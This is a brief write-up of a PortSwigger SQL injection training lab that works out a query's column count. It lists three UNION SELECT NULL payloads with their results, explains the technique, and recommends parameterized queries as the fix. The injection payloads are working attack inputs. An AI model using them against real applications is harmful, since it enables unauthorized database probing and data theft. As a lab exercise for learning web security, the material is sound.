# PortSwigger SQLi Lab 03 — UNION Attack (Determine Column Count)

- **Lab:** SQL injection UNION attack, determining the number of columns returned by the query
- **Goal:** Find how many columns the original query returns.
- **Payloads tested:**
  - `'+UNION+SELECT+NULL--` → error (column count is not 1)
  - `'+UNION+SELECT+NULL,NULL--` → error (not 2)
  - `'+UNION+SELECT+NULL,NULL,NULL--` → success (3 columns)
- **Result:** Query returns **3 columns**.
- **Why it works:** `UNION` requires both queries to have the same number of columns. `NULL` is convertible to any data type, so it works as a placeholder.
- **Fix:** Parameterized queries / prepared statements.
